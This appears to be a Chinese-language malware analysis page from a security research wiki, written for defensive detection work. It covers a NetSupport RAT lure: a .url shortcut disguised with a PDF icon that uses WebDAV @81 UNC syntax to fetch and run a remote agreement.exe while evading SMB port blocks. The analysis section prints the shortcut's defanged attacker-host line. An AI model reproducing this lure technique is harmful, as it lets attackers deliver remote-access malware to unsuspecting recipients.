---
type: sample-analysis
title: "Windows 2026-01 NetSupport 货运经纪合同诱饵 JGS_EXPRESS_INC_Broker_Carrier_A.url（Edge PDF 图标 + WebDAV 自定义端口 @81 UNC 直连 agreement.exe 实样）"
track: "高危权限诱导"
platform: "Windows"
family: "NetSupport-WebDAVPort81-URL"
sha256: "d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69"
sample_date: "2026-01-28"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/d06f795676ffe5d9/d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69.url"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69.zip"
parent_page: "[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控.md"
attack_surface: ["Windows-URL-WebDAV-UNC-Execution", "Windows-Commercial-RMM-Abuse"]
coercion_mechanisms: ["freight-logistics-broker-carrier-agreement-lure"]
evasion_techniques: ["webdav-custom-port-at81-unc-syntax", "msedge-pdf-icon-spoofing"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
---

# Windows 2026-01 NetSupport 货运经纪合同诱饵 JGS_EXPRESS_INC_Broker_Carrier_A.url（Edge PDF 图标 + WebDAV 自定义端口 @81 UNC 直连 agreement.exe 实样）

> 归属主线：`高危权限诱导` | 平台：`Windows` | 家族：`NetSupport-WebDAVPort81-URL` | 关联事件页：[[[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69` |
| **归档 SHA-256（MalwareBazaar）** | `d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69` |
| **原始样本名 / 格式 / 体积** | `JGS_EXPRESS_INC_Broker_Carrier_Agreement.pdf.url` / `url` / `223` bytes |
| **捕获时间 / 家族标签** | `2026-01-28` / `NetSupport` |
| **本地解压样本路径（永久留存）** | [d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69.url](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/d06f795676ffe5d9/d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69.url) |
| **本地原始加密归档（永久留存）** | [d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/d06f795676ffe5d9119976ceda9272ea2e7e09c2d7f63a793463ba4bdc8b8c69.zip) |

## 2. 核心逆向发现与攻击手法剖析

2026-01-28 实时捕获的面向北美货运与物流承运商（Broker-Carrier）的 **`NetSupport` 远控投递快捷方式 `JGS_EXPRESS_INC_Broker_Carrier_A.url`**（223 字节）。该实样精准演示了 2026 年绕过企业防火墙封堵 TCP 445（SMB）端口的成熟技巧：将图标伪装为 `msedge.exe, IconIndex=11`（PDF 文档图标），而在 `URL=` 字段写入 **`file://\\195[.]123[.]240[.]159@81\files\agreement[.]exe`**——利用 Windows WebClient 服务对 `@81` 语法的原生解析，自动经由 HTTP 非标 81 端口通过 WebDAV 远程挂载并执行外部恶意程序，规避 SMB 445 出口阻断！

### 实测字节级取证证据
- WebDAV 自定义端口 `@81` + Edge PDF 图标铁证：`IconIndex=11`、`IconFile=C:\Program Files (x86)\Microsoft\Edge\Application\msedge[.]exe`、`URL=file://\\195[.]123[.]240[.]159@81\files\agreement[.]exe`（223 字节）。

## 3. 端到端诱骗与执行链条

向物流承运商发送“JGS Express 货运代理协议” `.url` -> 受害者见 PDF 图标误双击 -> Windows WebClient 经 81 端口 WebDAV 拉起远程 `agreement.exe` 植入 `NetSupport Manager` 远控。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 针对 `.url` 指向外部裸 IP `file://\\<IP>@<Port>\*.exe` 100% 静态判黑；`HSDR` 禁用或拦截来自非内网 WebDAV 共享直接启动可执行文件。
